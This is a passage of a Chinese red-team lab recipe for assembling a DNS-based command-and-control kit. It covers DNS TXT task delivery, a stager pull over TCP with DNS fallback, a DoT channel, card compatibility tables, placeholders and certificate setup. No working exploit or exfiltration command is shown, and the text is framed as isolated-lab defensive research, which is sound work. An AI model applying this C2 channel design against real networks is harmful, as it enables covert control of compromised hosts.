# 纯 DNS C2 套件组装配方（R-C2X-D21）

配方编号：R-C2X-D21（D 文档编号续在现有最大编号 D20 之后；D01–D20 清单见 [RED-C2X-HANDOFF.md](../../RED-C2X-HANDOFF.md)「配套文档与组装任务」）。配方登记：已登记在同文件「组装配方总表」的「纯 DNS C2 套件」行。姊妹配方：[SMB P2P 套件](SMB-P2P套件.md)（D22）、[供应链投递演示包](供应链投递演示包.md)（D23）。

证据状态：**文档核对**（核对日期 2026-12-24）。本文逐张核对了所引用库内代码卡的卡头、占位符表、命令行选项、`构建：`/`校验：`、协议格式与「预期行为与失败分支」，未在本机重新编译卡 61/70/62/12/04/96，未在隔离靶场执行完整配方端到端联调，也未采集实机 Sysmon/Zeek 事件，因此不把任何卡的输出写成 `靶场实测`。第 5.7 节自写的 `dns_lab_query.py` 辅助器属于本配方的胶水工具（不是 R-C2X 代码卡），其离线 `--selftest`（纯内存）以及回环临时 mock 端口上的 UDP TC→TCP 跟随、base32 解码、A 记录、NXDOMAIN 与退出码 0/3/2 分支已在编写机上实测通过，临时端口与测试进程均已关闭；该结果只证明辅助器自身逻辑可用，不提升各代码卡或本配方的证据等级。

## 1. 目标、适用范围与安全边界

### 1.1 目标

在隔离靶场内，从库内**真实存在**的代码卡出发，按顺序完成「纯 DNS 权威记录与分片应答（61）→ TCP 优先、纯 DNS TXT 分片回退的 stager 拉取闭环（70）→ 自签证书下的 DoT 加密 DNS 与明文 UDP 回退对照（62）」，并对照 Sliver 编码（04）、D03/D04 信封客户端（12）与混合服务端（96）给出明确的协议边界与缺口说明。每一步给出可观察的成功判据、预期退出码、失败分支和回滚方法，使读者不把「标签布局或编码格式不同的两张 DNS 卡」硬拼成假闭环。

### 1.2 适用范围

- 操作系统：卡 61、70、62 的 Go 源码均可在 Windows 10/11 x64 或 Linux x64 构建运行（卡 62 卡内命令以 Windows 为主并注明 Linux 同源可构建）；卡 12 为 Windows C++17（MSVC + `dnsapi.lib`/`winhttp.lib`）客户端；卡 96 卡头限定 Linux 服务端口径（Go 1.22+）。
- 网络形态：本机回环 `127.0.0.1`，或仅主机模式（host-only）/无公网出口的内部虚拟交换机私网。所有域名只用 RFC 2606 保留的 `.test` 后缀（默认 `lab.test`、`t.lab.test`、`stage.lab.test`），不注册、不委派真实公网域名。
- 读者角色：隔离靶场中的防御研究者、检测规则编写者与学习者。DNS 隧道本身具有高频率、高熵子域与 TXT 应答等显著特征，本配方用于理解机制与观测点，不把 DNS 通道描述为隐蔽或不可检测。

### 1.3 安全边界与禁止项

1. **仅隔离靶场与自建权威域**：61、70、96 均不递归转发、不查询上游解析器；不要给它们配置公网权威 NS 委派，不要把自建服务暴露到公网 UDP/TCP 53 或 853。
2. **不访问公共解析器做隧道实验**：卡 12 的传统 DNS 模式只用 `<RESOLVER_IP>` 指向自建本地解析器/权威服务；DoH 模式只对自建端点（`127.0.0.1` 或隔离私网测试服务）。本配方默认只运行卡 12 的 `--selftest`（离线、不发包）。
3. **不执行载荷、不指向真实主机**：卡 61 与 62 只做编解码/固定应答，不执行任务；卡 70 拉取的文件只是自备测试字节（不执行），A/AAAA 记录里的 4/16 字节是合成数据，**绝不能当作 IP 地址去连接**。
4. **证书与私钥最小化**：卡 62 客户端只信任 `<TLS_CA>` 指定的 PEM 文件（不叠加系统公共根），默认流程**不需要**把测试根导入 Windows `Root` 存储或 Linux 信任锚；私钥文件只放隔离实验目录并在结束删除。
5. **遵守靶场证据规范**：快照、时钟偏差、遥测配置备份与原始输出脱敏归档按 [隔离靶场与证据规范](隔离靶场与证据规范.md)（D17）执行。原始证据留在仓库外的靶场本地证据目录，正式文档只记 `文档核对` 或后续经实测回填的证据状态，不在正式文档中链接 `work/`。

## 2. 拓扑、协议分层与对接矩阵

### 2.1 分层拓扑

```text
路径 A（纯 DNS 权威记录与编解码观测，必选）
  dns_lab_query.py（自写断言辅助器，直连 UDP/TCP 5353，不改系统 DNS）
      │  qname = <seq>.<session>.lab.test；qtype = TXT / A / AAAA
      ▼
  R-C2X-61 DNS权威服务端编解码（127.0.0.1:5353，UDP + TCP 双实例，--task-file / --upstream-file 本地预置字节）

路径 B（TCP 优先、纯 DNS TXT 回退的 stager 拉取闭环，必选；内部线格式自洽）
  R-C2X-70 --role client ──① TCP <STAGING_HOST>:9443（长度+CRC32+SHA256+body）──▶ R-C2X-70 --role server
      │                                                                 │（读入内存的 stage_src.bin）
      └─② TCP 失败时回退：直连 UDP <STAGING_HOST>:53 查 s<seq>.stage.lab.test TXT ─▶ 同上服务端
            重组后核对总长与整段 SHA-256 → 写客户端 <STAGE2_PATH>（服务端源文件与客户端目标分开路径）

路径 C（自签证书 + DoT 加密 DNS 与明文 UDP 回退对照，必选；固定测试应答，不承载任务信封）
  R-C2X-62 --mode client ── TLS 握手（ALPN=dot、ServerName=<DOT_HOST>、只信 <TLS_CA>）──▶ R-C2X-62 --mode server
      │                         连接/握手/读写出错时粘性降级（非 strict 继续跑完；--strict 非零退出）
      └────────────────────── 明文 UDP 查询 <DNS_SERVER>（如 127.0.0.1:5354） ──▶ R-C2X-62 --mode udp

对照路径 D/E（离线自检与协议差异核对，可选，不与 A/B/C 混接为成功链路）
  R-C2X-12（DNS/DoH 信封客户端，echo 骨架）── --selftest（离线 118 项检查）；实发需专用服务端（缺口 G-DNS-2）
  R-C2X-04（Sliver DNS 标签编码校验单元 dnscheck）── 离线编解码/分片自检；框架联调走 D05 / D09
  R-C2X-96（DNS 下行/上行分片 + HTTPS POST /result 混合服务端）── --selftest 与回环 --labcheck（非纯 DNS 闭环）
```

### 2.2 线上格式与跨卡对接矩阵（先核对再组装）

下表结论来自各卡正文、配置表与源码中的查询名构造/解析函数静态交叉核对；它们解释了为什么某些卡**不能**直接连起来跑通。

| 卡 / 组件 | 查询名格式（相对域后缀） | TXT / A 线上语义 | 会话、鉴权与任务模型 | 能否直接对接 |
| --- | --- | --- | --- | --- |
| R-C2X-61（权威端） | `<seq>.<session>` 恰好 2 个标签：`<seq>` 为 1–10 位十进制 `uint32`，`<session>` 为 `^[0-9a-f]{16}$` | TXT：本地任务字节（`--task-file` 或内置演示字节）base32 无填充，单 character-string ≤255，总长 ≤`<MAX_TXT_BYTES>`；A/AAAA：返回**本地预置 `--upstream-file` 演示上行字节**的 4/16 字节视图（不是从 qname 解出的客户端数据） | 无会话注册、无 `<AUTH_TOKEN>`、无任务队列；按 `(session, seq, qtype)` 做应答缓存；所有合法 qname 查到同一份预置任务 | 可与任意标准 DNS 查询器（本配方 `dns_lab_query.py`、`dig`）核对报文；**不能**与 12、70 客户端直接互通 |
| R-C2X-70（服务端与客户端同源） | `s<seq>.<STAGE_ZONE>`（`seq` 从 0 起；`seq=0` 兼元数据） | 单个 character-string：`cskf\|<seq>\|<totalChunks>\|<totalBytes>\|<64位sha256hex>\|<base32无填充>`，单分片原始固定 96 B（末片除外），TTL 固定 60，UDP 应答约 ≤289 B（不做 TC/TCP DNS） | staging 文件拉取协议：TCP 帧 `[4B N][4B CRC32][32B SHA-256][body]` 优先，失败回退 DNS TXT；核对总长与整段 SHA-256 才落盘 | **客户端与服务端同卡闭环**；其 `cskf\|...` 格式与 61 的纯 base32 TXT 不同，客户端不能改连 61 拉取 |
| R-C2X-62（client/server/udp 同源） | 直接查询 `<DNS_DOMAIN>` 根名或其固定测试名（客户端按 `<DNS_DOMAIN>` 发查询，不拼 `<seq>.<session>` 前缀） | 服务端/UDP 模拟端固定回 A=`127.0.0.1`、TXT=`cskf-lab-dot-ok`（非 `<DNS_DOMAIN>` 回 NXDOMAIN，非 A/TXT 回 NOTIMP）；DoT 帧为 2 字节大端长度前缀 + DNS 报文 | 无 D03 信封、无任务、无鉴权令牌；TLS 只信任 `<TLS_CA>`，`NextProtos=["dot"]`；失败粘性回退 `<DNS_SERVER>` | 同卡 `--mode client` ↔ `--mode server`（DoT）和 `--mode client` ↔ `--mode udp`（回退）；不与 61/12/70 混接 |
| R-C2X-12（DNS/DoH 信封客户端） | `<seq>-<total>.<idx>-<count>.data-label…<TUNNEL_DOMAIN>`（首标签 `<seq>-<total>` 含连字符，后接块序号/块数与 Base32 数据标签） | TXT 应答承载 D03 `task`/`ack`/`error` 信封（或注册响应 JSON），A 记录 4 字节短确认；按 `(sid,tid,seq,total)` 重组 D03 信封 | 按 D03 `beacon` → `task`（内置 echo 骨架）→ `result` → `ack`；直接用配置的 `<SESSION_ID>`，**未实现首轮 `/register` JSON 交换** | 标签布局与 61/96 都不同；直接对 61 发包会因标签数不为 2/格式不符收到 NXDOMAIN。当前无同布局已交付服务端（缺口 G-DNS-2） |
| R-C2X-96（混合服务端） | `<seq>.<session>` 恰好 2 个标签；但 `<seq>` 是 Sliver 风格 `DNSMessage`（17 字节头 + ≤`<CHUNK_SIZE>` 数据，`<CHUNK_SIZE>` 硬上限 21）的 base32 无填充编码 | A（4 B 切片）/AAAA（16 B 切片）/TXT 下行任务；`msgNOP`/`msgINIT` 无任务回 `dns_idle` 哨兵地址，无任务 `msgPOLL` 回 NXDOMAIN | `POST /task` 入队（Bearer `<AUTH_TOKEN>`），结果经 HTTPS `POST /result` 入库并与 DNS 上行重装缓冲配对 | 只与本卡 `--labcheck` 内置配对客户端按同源流程闭环；**不能**与 12 互通；因结果回传走 HTTPS，不属于「纯 DNS」任务结果通道 |
| R-C2X-04（Sliver 编码校验） | Sliver 标签切分与 `subdataSpace` 子域空间规则（独立 `dnscheck.go` 校验单元） | 复现 Sliver `INIT`/`NOP`/`POLL`/`DATA_*` 编码与分片模型的辅助校验；框架实际运行由 Sliver 自身承担 | 辅助单元不含 Sliver teamserver 网络服务 | 离线自检独立成立；与 61/70/12 编码不通用；Sliver 框架联调见 [Sliver与Caldera本地套件](Sliver与Caldera本地套件.md)（D09）与 [源码对照与部署](../../知识库/网络流量/控制通道与远程任务/代码卡/sliver/源码对照与部署.md)（D05） |

### 2.3 组装顺序总原则

1. 先离线 `--selftest` 再绑定端口：任何一张卡的 `--selftest` 未过，不进入监听与联调步骤。
2. 先单卡/同卡闭环，后跨卡对照：61 用查询辅助器验证报文，70 用自己的 server 配自己的 client，62 用自己的 client 配自己的 server/udp。跨卡只允许做「明确标注为预期失败/差异演示」的对照（第 7.3 节 A-NEG-1）。
3. 不改公共契约文件：D02 占位符总表、D18 术语表与 D02/D03 表单的维护由维护者统一合并，本文只按现有卡内声明复用占位符。

## 3. 卡清单与缺口清单

### 3.1 按组装顺序的库内卡与文档清单（链接均已核对存在）

| 顺序 | 编号与库内相对链接 | 语言 / 依赖与版本 | 本配方中的装配职责 | 权限与端口前提 | 必选 / 可选 | 证据状态 |
| --- | --- | --- | --- | --- | --- | --- |
| 0 | [公共约定](公共约定.md)（D02）、[数据契约](../数据契约.md)、[写作规范](../写作规范.md) | Markdown 契约 | 四层配置优先级、JSON Lines 字段、退出码 0–4 与 `E_*` 短码、脱敏口径 | 只读 | 必选契约 | 文档核对 |
| 0 | [协议与帧格式约定](../../知识库/网络流量/控制通道与远程任务/代码卡/协议与帧格式约定.md)（D03）、[API契约](../../知识库/网络流量/控制通道与远程任务/代码卡/server/API契约.md)（D04） | Markdown 契约 | D03 Base32 编码/分片规则；D04 §10.1 DNS 语义映射与 §9.5 实验 CA/OpenSSL 命令 | 只读 | 必选契约 | 文档核对 |
| 1 | [DNS权威服务端编解码.md](../../知识库/网络流量/控制通道与远程任务/代码卡/transport/DNS权威服务端编解码.md)（R-C2X-61） | Go 1.21+（D02 基线取 1.22+）、`github.com/miekg/dns` v1.1.x | 路径 A 权威服务端：TXT base32 多串分片、A/AAAA 分片视图、低 TTL、TC 截断、重复 seq 缓存、NXDOMAIN/SERVFAIL | 绑定非特权端口 5353 普通用户即可；绑定 53 需 root/Administrator | **必选**（路径 A） | 文档核对 |
| 2 | [TCP与DNS_stager拉取.md](../../知识库/网络流量/控制通道与远程任务/代码卡/transport/TCP与DNS_stager拉取.md)（R-C2X-70） | Go 1.22+，纯标准库（无第三方模块） | 路径 B 同源 server/client：TCP staging 优先、纯 DNS TXT 分片回退、缺片重查 ≤3、整段 SHA-256 校验落盘 | 服务端同时绑 TCP `<STAGING_PORT>` 与 **固定 UDP 53**：Windows 服务端需管理员，Linux 需 root/`CAP_NET_BIND_SERVICE` 或网络命名空间 | **必选**（路径 B） | 文档核对 |
| 3 | [DoT客户端通道.md](../../知识库/网络流量/控制通道与远程任务/代码卡/transport/DoT客户端通道.md)（R-C2X-62） | Go 1.21+，纯标准库；OpenSSL 3.x（卡内标 3.5 LTS）生成测试证书 | 路径 C DoT 加密 DNS、连接复用/空闲重连、证书失败或端口不可达时的粘性明文 UDP 回退与 `--strict` 对照 | 使用 `--dot-port 1853`、`<DNS_SERVER>=127.0.0.1:5354` 时普通用户即可；私钥本地可读 | **必选**（路径 C，加密 DNS 与降级对照） | 文档核对 |
| 4 | [DNS与DoH隧道.md](../../知识库/网络流量/控制通道与远程任务/代码卡/channel/DNS与DoH隧道.md)（R-C2X-12） | C++17 MSVC 19.3x / VS 2022 17.x x64、Windows SDK 10.0.22621、`dnsapi`/`winhttp`/`bcrypt` | D03 信封客户端离线自检（118 项）；核对 `<seq>-<total>.<idx>-<count>.data-label` 布局与未实现 register 的边界 | Windows 普通用户编译/自检；`--selftest` 不查系统 DNS、不发包 | 可选（协议对照） | 文档核对 |
| 5 | [DNS标签编码与分片.md](../../知识库/网络流量/控制通道与远程任务/代码卡/sliver/DNS标签编码与分片.md)（R-C2X-04） | Go 1.21+ 纯标准库（辅助单元 `dnscheck.go`） | Sliver DNS 标签编码、分片与逆序/重复重组离线自检 | 普通用户，离线运行不监听端口 | 可选（框架编码对照） | 文档核对（卡内记录其辅助单元作者侧编译自检通过，本配方未重跑） |
| 6 | [自研DNS与HTTP混合C2服务端.md](../../知识库/网络流量/控制通道与远程任务/代码卡/server/自研DNS与HTTP混合C2服务端.md)（R-C2X-96） | Go 1.22+、`golang.org/x/net` v0.33.0（离线缓存）、OpenSSL、jq | 混合模式对照：`--selftest` 与回环 `--labcheck`；说明为何它不是纯 DNS 结果通道 | 卡头为 Linux 服务端口径；`--labcheck` 仅用回环临时监听 | 可选（混合对照） | 文档核对 |
| 7 | [检测映射-C2网络.md](../../知识库/检测响应/免杀与终端规避/代码卡/检测映射-C2网络.md)（D15）、[检测映射-主机与内存.md](../../知识库/检测响应/免杀与终端规避/代码卡/检测映射-主机与内存.md)（D16）、[离线小模型使用说明](离线小模型使用说明.md)（D20） | Markdown 参考 | DNS/SMB 网络与主机遥测字段、ATT&CK ID、Zeek `dns.log` 与 Sysmon 22 覆盖边界、通用分段拼合脚本 | 只读 | 必选参考 | 文档核对 |

### 3.2 缺口清单（库内当前没有对应代码卡，明确标注，不编造文件名）

下表「缺失组件」只写能力与责任描述，**不给出虚构的 Markdown 文件名或相对链接**。本配方内的自写胶水脚本只补齐测试客户端/断言侧的最小能力，不替代完整的 C2 服务端/植入体卡。

| 缺口编号 | 缺失的卡 / 组件能力（库内未交付） | 为什么现有卡不能直接替代 | 对本配方的影响与临时处理 |
| --- | --- | --- | --- |
| G-DNS-1 | 与 61 文法配套的纯 DNS 植入体客户端卡（生成 `<seq>.<session>.<DNS_DOMAIN>` 合法查询、按 61 的多串 TXT 规则解码 base32 任务，并把结果编码进查询标签或约定上行） | 61 明确只含权威侧且不含客户端；12 的查询名是 `<seq>-<total>.<idx>-<count>` 首标签带连字符，61 会判非法回 NXDOMAIN；70 的 TXT 串带 `cskf\|` 前缀与元数据，也不是 61 的纯 base32 格式 | 61 路径用自写 `dns_lab_query.py` 作为**测试查询器**核对权威应答，不把它称为植入体或 C2 会话；完整客户端能力留作补卡缺口 |
| G-DNS-2 | 与 12 锁定的 `<seq>-<total>.<idx>-<count>.data-label…` 布局、D03 信封与 D04 §10.1 TXT 映射一致的自研权威服务端卡（含首轮 register JSON TXT 交换、`task`/`ack`/`error` TXT 下发与 `result` 分片 TXT 重组） | 61 的 `<seq>` 是十进制且只下发本地静态任务文件；96 的 `<seq>` 是二进制 `DNSMessage` 的 base32 且结果配对走 HTTPS `POST /result`；两者都不接收 12 的查询名格式 | 12 在本配方只做离线 `--selftest`（验证 118 项本地解析/重组断言），不做在线「假闭环」；第 7.3 节给预期失败的负向对接断言验证差异 |
| G-DNS-3 | 纯 DNS 双向结果回传且符合 D03/D04 信封与鉴权（`<AUTH_TOKEN>` 语义映射）的完整服务端+植入体配对卡（结果全部经 DNS TXT/标签返回，不借道 HTTPS `POST /result`） | 96 的结果回传走 HTTPS `/result`；61 不执行命令也不解析结果；12 有 echo 骨架但无服务端 | 纯 DNS 拉取闭环由 70（staging 文件拉取，非交互式任务会话）承担；任务级纯 DNS 结果闭环列为缺口，登记到 [RED-C2X-HANDOFF.md](../../RED-C2X-HANDOFF.md) 后续演化参考 |
| G-DNS-4 | 卡 61 的 Linux/Windows 跨机权威域委派与本地缓存解析器（如 dnsmasq/unbound/BIND 仅在隔离私网做 `.test` 正向解析转发）开箱配置代码卡 | 61 本身只监听 IP 端口，不充当递归解析器；客户端跨机经系统解析器查询时需要本机缓存解析器把 `<DNS_DOMAIN>` 转发到 61 | 本配方默认查询器/客户端**直连权威 IP 端口**绕过递归（测试工具直连或 70 自定义 `Dial`）；跨机系统解析器路径标为可选靶场配置，非本配方必选断言 |
| G-DNS-5 | 植入体整合胶水卡：把 DNS 通道卡接入 [任务分发器与命令路由表.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/任务分发器与命令路由表.md)（R-C2X-129）与真实命令执行而不只用 echo/静态文件 | 61/62/70 不执行任务；12 仅内置 echo；且 129 使用 16 字节二进制信封、与 D03/D04 存在差异（该已知差异亦记录在 RED-C2X-HANDOFF「待补齐范围与后续演化」） | 本配方全部载荷/任务为固定测试字节或 echo，不调用命令执行模块，避免未整合硬拼 |

## 4. 装配前置：隔离网络、自建域名、自签证书与本地 DNS

### 4.1 隔离网络与快照前置

1. **虚拟网络**：虚拟机使用「仅主机模式（Host-only）」或「内部网络（Internal Network）」虚拟交换机，不启用 NAT 转发到公网；若物理机需离线补丁管理，实验期间断开该虚拟网卡的默认网关。确认靶场出站规则阻断到公网地址的 UDP/TCP 53 与 TCP 853（在主机边界防火墙/虚拟网络 ACL 层做，不在被测程序内绕过）。
2. **网卡与防火墙核对（只读）**：在实验前记录监听端口基线与网卡 DNS 配置，避免与既有本地 DNS（如 systemd-resolved 监听 127.0.0.53:53、Windows DNS Server 服务或既有代理）冲突：

```powershell
# 校验：Windows 只读基线（在实验 VM 的 PowerShell 执行；不改任何系统设置）
Get-DnsClientServerAddress -AddressFamily IPv4 | Format-Table InterfaceAlias, ServerAddresses
Get-NetTCPConnection -State Listen -ErrorAction SilentlyContinue |
  Where-Object { $_.LocalPort -in @(53, 853, 5353, 5354, 9443, 1853) } | Format-Table LocalAddress, LocalPort, OwningProcess
Get-NetUDPEndpoint -ErrorAction SilentlyContinue |
  Where-Object { $_.LocalPort -in @(53, 5353, 5354) } | Format-Table LocalAddress, LocalPort, OwningProcess
```

```bash
# 校验：Linux 只读基线（在隔离 Linux 靶场执行）
ss -ltnup | grep -E ':(53|853|5353|5354|1853|9443)\b' || echo 'baseline ports free'
cat /etc/resolv.conf   # 只读查看；本配方默认不改该文件
```

3. **快照**：在虚拟化平台对每台实验 VM 创建干净基线快照（例如命名 `cskf-predns-baseline`），并记录快照名 `<SNAPSHOT_NAME>`；操作边界与清理复验遵循 [隔离靶场与证据规范](隔离靶场与证据规范.md)（D17）。若靶机已安装 Sysmon，先导出当前配置（命令见第 8 节），不在本配方中卸载既有安全监控。

### 4.2 自建域名与本地 DNS 服务策略

- **域名取值**：统一使用 RFC 2606 保留域 `.test`：卡 61 默认 `<DNS_DOMAIN>` = `lab.test`（也可用 `dns.lab.test`，但注意 61 查询名文法要求后缀剥离后恰好 2 个标签 `<seq>.<session>`，因此查询名总长后缀要一致）；卡 70 用 `<STAGE_ZONE>` = `stage.lab.test`；卡 62 用 `<DOMAIN>` = `lab.test`；卡 12 默认 `<TUNNEL_DOMAIN>` = `t.lab.test`。
- **本地 DNS 服务的两种理解分开**：
  1. 卡 61、70 服务端、62 `--mode udp` 本身就是**本地权威/应答服务进程**，直接绑定本机 IP 与端口应答 `.test` 域查询，不负责递归解析互联网域名。
  2. 本配方默认**不修改系统 DNS**：61 路径由 `dns_lab_query.py` 直接发 UDP/TCP 报文到 `127.0.0.1:5353`（或指定私网 IP 端口）；70 路径客户端通过 `net.Resolver{PreferGo: true, Dial: ...}` 直接向 `<STAGING_HOST>:53` 发 UDP 报文（卡 70 源码注释明确其绕过 `/etc/resolv.conf` 与系统解析器）；62 路径客户端直接 TCP 连 `<DOT_HOST>:<DOT_PORT>` 做 TLS，回退 UDP 时直连 `<DNS_SERVER>`。
  3. 只有可选项卡 12 的 `--mode dns`（传统 `DnsQuery_A`）要求靶机系统解析器列表包含 `<RESOLVER_IP>`，本配方默认不运行其在线模式（原因见 G-DNS-1/G-DNS-2）。如后续补卡做跨机委派实验，只在隔离 VM 修改测试网卡 DNS 或本地 stub 区域，写前备份、回滚按第 9 节恢复，绝不改动生产解析器。

### 4.3 自签证书生成（OpenSSL 3.x，不导入系统信任库）

卡 62 的 DoT 服务端与客户端只使用文件证书：服务端校验 `<TLS_CERT>`/`<TLS_KEY>` 匹配及叶证书 SAN 包含 `<DOT_HOST>`（`VerifyHostname`），客户端 `RootCAs` 只放入 `<TLS_CA>` 并核对 `ServerName=<DOT_HOST>` 与 ALPN `dot`。按 D04 §9.5 流程在 `<LAB_ROOT>/certs` 生成测试根与叶证书（将 `<C2_HOST>` 视为 `127.0.0.1`，SAN 用 `IP:127.0.0.1` 并可同时附加 `DNS:dot.lab.test`）：

```bash
# 构建/签发：在隔离靶场的 bash（Linux 或 Git Bash）中执行；先创建 <LAB_ROOT>/certs 并 cd 到 <LAB_ROOT>
# 变量仅为当前会话临时使用；certs/ca.key 为测试 CA 私钥，只在本地实验目录保留，结束时删除。
mkdir -p certs && cd certs
# 1) 自签实验 CA（OpenSSL 3.0+ 推荐 -noenc，替代已弃用的 -nodes）
openssl req -x509 -newkey rsa:2048 -sha256 -days 3650 -noenc \
  -keyout ca.key -out ca.crt \
  -subj "/CN=CSKF Lab DNS Root CA" \
  -addext "basicConstraints=critical,CA:TRUE,pathlen:0" \
  -addext "keyUsage=critical,keyCertSign,cRLSign"
# 2) 服务端密钥与 CSR：CN=127.0.0.1，SAN 同时含 IP:127.0.0.1 与 DNS:dot.lab.test（满足卡 62 VerifyHostname）
openssl req -new -newkey rsa:2048 -sha256 -noenc \
  -keyout server.key -out server.crt.csr \
  -subj "/CN=127.0.0.1" \
  -addext "basicConstraints=critical,CA:FALSE" \
  -addext "keyUsage=critical,digitalSignature,keyEncipherment" \
  -addext "extendedKeyUsage=serverAuth" \
  -addext "subjectAltName=IP:127.0.0.1,DNS:dot.lab.test"
# 3) 用实验 CA 签发叶证书并核对扩展已写入（SAN 与 basicConstraints 均须存在）
openssl x509 -req -in server.crt.csr -sha256 -days 825 \
  -CA ca.crt -CAkey ca.key -CAcreateserial -copy_extensions copy -out server.crt
openssl x509 -in server.crt -noout -ext subjectAltName,basicConstraints
# 4) 链与服务器用途校验：首行预期为 server.crt: OK
openssl verify -CAfile ca.crt -purpose sslserver server.crt
cd ..
```

预期成功判据：`openssl x509 -ext` 输出包含 `IP Address:127.0.0.1` 与 `DNS:dot.lab.test`；`openssl verify` 输出 `server.crt: OK` 且退出码 0。若 `openssl verify` 报 `unable to verify` 或 SAN 不含 `IP:127.0.0.1`，卡 62 的 server 自检会因 `VerifyHostname` 失败退出 3（`E_VERIFY`），必须重签，不能用 `InsecureSkipVerify` 绕过（卡 62 本身也不提供该开关）。

### 4.4 占位符取值表（D02 基线 + 卡内已声明扩展）

下表只列本配方用到的占位符；类型、四层优先级与字符集以 [公共约定](公共约定.md)（D02）和各卡配置表为准。标注「卡内扩展」的占位符由对应卡自行声明，跨卡复用登记到 D02/D18 由维护者统一处理，本配方不改公共表。

| 占位符 | 本配方取值（隔离靶场） | JSON 字段 | 环境变量 | 所属范围 |
| --- | --- | --- | --- | --- |
| `<LAB_ROOT>` | 实验根目录，如 `/tmp/cskf-lab-dns` 或 Windows `C:\cskf-lab\dns`（示例路径，仓库外） | 无（目录约定） | 无 | 配方级路径占位 |
| `<DNS_DOMAIN>` / `<DOMAIN>` | `lab.test` | `domain` | `CSKF_DOMAIN`（61）/ `CSKF_DOMAIN`（62 `--domain`） | D02 基线（61 用 `--dns-domain` 覆盖同义参数） |
| `<DNS_BIND_IP>` | `127.0.0.1` | `listen_host` | `CSKF_LISTEN_HOST` | 61 卡内映射（对应 D02 `<LISTEN_HOST>`） |
| `<PORT>` | `5353`（61 避开特权 53） | `port` | `CSKF_PORT`（命令行 `--dns-port`） | 61 对 D02 `<PORT>` 的覆写 |
| `<DNS_TTL>` | `60`（61 卡内默认；用于验证固定 TTL 断言） | `dns_ttl` | `CSKF_DNS_TTL` | 61 卡内扩展 |
| `<MAX_TXT_BYTES>` | `1024`（默认；负向测试临时改 `64`） | `max_txt_bytes` | `CSKF_MAX_TXT_BYTES` | 61 卡内扩展 |
| `<MAX_UDP_DNS>` | `512`（默认；无 EDNS0 时 UDP 上限） | `max_udp_dns` | `CSKF_MAX_UDP_DNS` | 61 卡内扩展 |
| `<STAGING_HOST>` | `127.0.0.1`（跨机为隔离私网 `<TARGET_IP>`） | `staging_host` | `CSKF_STAGING_HOST` | 70 卡内扩展 |
| `<STAGING_PORT>` | `9443`（故意改 `19443` 触发客户端 TCP 失败回退） | `staging_port` | `CSKF_STAGING_PORT` | 70 卡内扩展 |
| `<STAGE_ZONE>` | `stage.lab.test` | `stage_zone` | `CSKF_STAGE_ZONE` | 70 卡内扩展 |
| `<STAGE2_PATH>` | 服务端 `./stage_src.bin`；客户端 `./out/pull_dns.bin`（二者必须分开） | `stage2_path` | `CSKF_STAGE2_PATH` | 70 卡内扩展 |
| `<DOT_HOST>` / `<DOT_PORT>` | `127.0.0.1` / `1853`（非特权替代 853） | `dot_host` / `dot_port` | 按卡内规则 `CSKF_DOT_HOST` 等；推荐显式 `--dot-*` 参数 | 62 卡内扩展 |
| `<DNS_SERVER>` | `127.0.0.1:5354`（62 回退 UDP 目标与 `--mode udp` 监听地址） | `dns_server` | `CSKF_DNS_SERVER`（命令行 `--dns-server`） | D02 基线（支持 `ip:port`） |
| `<TLS_CA>` / `<TLS_CERT>` / `<TLS_KEY>` | `./certs/ca.crt` / `./certs/server.crt` / `./certs/server.key` | `tls_ca` / `tls_cert` / `tls_key` | `CSKF_TLS_CA` 等 | D02 基线（不导入系统 Root） |
| `<TUNNEL_DOMAIN>` / `<RESOLVER_IP>` | `t.lab.test` / `127.0.0.1`（仅 12 离线自检或预留说明用） | `tunnel_domain` / `resolver_ip` | `CSKF_TUNNEL_DOMAIN` 等 | 12 卡内扩展 |
| `<SESSION_ID>` | `a1b2c3d4e5f60718`（D02 示例 16 位小写 hex，61 查询标签要求同格式） | `session_id` | `CSKF_SESSION_ID` | D02 基线 |
| `<LOG_LEVEL>` | `DEBUG`（联调时看 `dns.*`/`dot.*` 明细）或 `INFO` | `log_level` | `CSKF_LOG_LEVEL` | D02 基线 |

注意：**不要同时把 61、70 或 62 的配置写进同一个 `cskf.json` 并假设互不干扰**。虽然不同卡会忽略未知字段并记 `config.unknown` WARN，但 61 的 `port=5353` 与 D02 通用的 `c2_port` 含义不同；本配方为每张卡用**各自目录**下的独立 `cskf.json`，并通过命令行显式指定 `--config`，减少环境变量残留串扰。每轮开始前清空当前会话旧的 `CSKF_*` 环境变量（PowerShell：`Get-ChildItem Env:CSKF_* | Remove-Item`；Bash：`env | sed -n 's/^\(CSKF_[A-Z0-9_]*\)=.*/\1/p' | xargs -r unset`，仅作用于当前 shell 子进程）。

## 5. 分步装配与构建（按顺序执行）

### 5.1 建立实验目录与拼合源码

所有源文件从库内卡片的代码块拼合，产物放在仓库外的 `<LAB_ROOT>` 下，**不修改仓库内的卡片 Markdown，不提交任何二进制或日志**。

分段拼合使用 [离线小模型使用说明](离线小模型使用说明.md)（D20）第 5.5.1 节「按段号拼合代码卡的临时辅助脚本」的 `extract_card_blocks.py`（Python 3.11+ 标准库；该脚本只匹配代码块前 4 行内带「文件名 第 n/N 段」标注的代码块，自动跳过 JSON/JSONL 示例块并校验段号连续）。把该脚本保存为 `<LAB_ROOT>/aux/extract_card_blocks.py` 后，先设仓库根环境变量（按你检出仓库的实际路径）再执行：

```bash
# 校验/准备：Linux/bash 环境（Go 1.22+、Python 3.11+ 已离线安装；go env 可离线查询缓存）
export REPO_ROOT="/path/to/CyberSecurityKnowledgeFramework"   # 替换为你的本地仓库根绝对路径
export LAB_ROOT="/tmp/cskf-lab-dns"
mkdir -p "$LAB_ROOT"/{aux,61,70_srv,70_cli,62,certs,logs}
EX="$LAB_ROOT/aux/extract_card_blocks.py"
C2="$REPO_ROOT/知识库/网络流量/控制通道与远程任务/代码卡"

# 拼合 61、70、62 的 Go 源码到各自目录（脚本在缺段、重段时会非零退出，不带病继续）
python3 -B "$EX" "$C2/transport/DNS权威服务端编解码.md" DNS权威服务端编解码.go "$LAB_ROOT/61/DNS权威服务端编解码.go"
python3 -B "$EX" "$C2/transport/TCP与DNS_stager拉取.md" TCP与DNS_stager拉取.go "$LAB_ROOT/70_srv/TCP与DNS_stager拉取.go"
cp "$LAB_ROOT/70_srv/TCP与DNS_stager拉取.go" "$LAB_ROOT/70_cli/TCP与DNS_stager拉取.go"
python3 -B "$EX" "$C2/transport/DoT客户端通道.md" DoT客户端通道.go "$LAB_ROOT/62/DoT客户端通道.go"
```

```powershell
# 校验/准备：Windows PowerShell 等价命令（路径按实际仓库盘符修改；仓库路径不写入正式报告）
